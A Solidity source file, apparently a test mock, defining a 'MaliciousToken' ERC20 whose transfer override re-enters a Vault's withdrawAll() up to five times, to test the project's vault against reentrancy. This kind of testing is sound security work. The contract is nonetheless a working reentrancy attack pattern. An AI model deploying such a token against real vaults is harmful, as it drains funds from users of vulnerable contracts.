// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "@openzeppelin/contracts/token/ERC20/ERC20.sol";
import "../../src/Vault.sol";



contract MaliciousToken is ERC20 {
    Vault public vault;
    bool public attacking;
    uint256 public attackCount;


    constructor() ERC20("Malicious Token", "MAL") {}


    function setVault(address _vault) external {
        vault = Vault(_vault);
    }

    function startAttack() external {
        attacking = true;
        attackCount = 0;
    }

    function stopAttack() external {
        attacking = false;
    }


    function transfer(address to, uint256 amount) public override returns (bool) {
        bool succes = super.transfer(to, amount);
        if (attacking && attackCount < 5) {
            attackCount++;
            vault.withdrawAll();
        }
        return succes;
    }
    
    function mint(address to, uint256 amount) external {
        _mint(to, amount);
    }

}




